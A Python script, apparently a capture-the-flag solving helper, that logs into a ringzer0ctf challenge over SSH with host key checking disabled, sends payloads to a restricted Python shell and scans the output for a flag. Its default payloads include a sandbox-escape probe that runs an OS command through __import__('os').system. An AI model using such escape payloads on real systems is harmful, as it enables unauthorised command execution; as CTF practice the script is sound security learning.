#!/usr/bin/env python3
import argparse
import re
import sys
import time

import pexpect


def run(user: str, password: str, port: int, payloads: list[str]) -> str:
    cmd = (
        f"ssh -tt -o StrictHostKeyChecking=no -o UserKnownHostsFile=/dev/null "
        f"-o PreferredAuthentications=password -o PubkeyAuthentication=no "
        f"-p {port} {user}@challenges.ringzer0ctf.com"
    )
    child = pexpect.spawn(cmd, encoding="utf-8", timeout=12)
    transcript = []

    def take(label: str = ""):
        time.sleep(0.2)
        try:
            chunk = child.read_nonblocking(size=4096, timeout=1)
            transcript.append(chunk)
            return chunk
        except pexpect.TIMEOUT:
            return ""
        except pexpect.EOF:
            return ""

    try:
        idx = child.expect([r"[Pp]assword:", r"continue connecting", pexpect.EOF, pexpect.TIMEOUT], timeout=15)
        transcript.append(child.before)
        if idx == 1:
            child.sendline("yes")
            child.expect(r"[Pp]assword:", timeout=10)
            transcript.append(child.before)
        elif idx != 0:
            return "".join(transcript) + "\n[connect failed]\n"
        child.sendline(password)
        try:
            child.expect(r">", timeout=10)
            transcript.append(child.before + child.after)
        except pexpect.TIMEOUT:
            take()
        for payload in payloads:
            transcript.append(f"\n>>> {payload}\n")
            try:
                child.expect(r">", timeout=2)
                transcript.append(child.before + child.after)
            except pexpect.TIMEOUT:
                pass
            child.sendline(payload)
            child.sendline("")
            for _ in range(4):
                take()
        child.sendline("exit")
        take()
    finally:
        try:
            child.close(force=True)
        except Exception:
            pass
    return "".join(transcript)


def main() -> int:
    ap = argparse.ArgumentParser()
    ap.add_argument("--user", required=True)
    ap.add_argument("--password", required=True)
    ap.add_argument("--port", type=int, required=True)
    ap.add_argument("payload", nargs="*")
    ns = ap.parse_args()
    payloads = ns.payload or ["help", "dir()", "globals()", "__import__('os').system('id')"]
    out = run(ns.user, ns.password, ns.port, payloads)
    print(out)
    m = re.search(r"FLAG-[A-Za-z0-9_-]+", out)
    if m:
        print(f"FOUND_FLAG={m.group(0)}")
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
